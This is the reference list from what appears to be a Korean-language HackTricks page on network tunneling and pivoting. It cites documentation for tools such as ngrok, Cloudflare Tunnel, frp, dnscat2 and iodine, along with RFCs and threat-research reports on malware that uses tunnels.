- [26] [Proxifier 문서](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier 프록시화 규칙](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 매뉴얼](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng README](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: 도메인 이름 - 구현 및 명세](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng README](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok Agent CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok 웹 검사 인터페이스](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok 가상 호스트](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok Agent Config v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel 개요](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel 원본 매개변수](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel 설정](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel 구성 파일](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel 실행 매개변수](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp 개념](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH Tunnel Gateway](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU 네트워킹 문서](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale 소스 저장소](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: BOF-PE에서 CDN을 경유하는 Tailnet 구축](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI 명령](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer와 터널링](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux 백도어, 공개 STUN 인프라 악용](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT 세션 순회 유틸리티(STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - 유니캐스트 UDP를 위한 NAT 동작 요구 사항](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine malware, 네트워크 탐지 회피에 Tailscale의 tailcat 사용](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil 구성: 피어 연결](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil FAQ: 익명성과 피어링](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: MythicRatatoskr Yggdrasil 지원 백도어](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)

{{#include ../banners/hacktricks-training.md}}
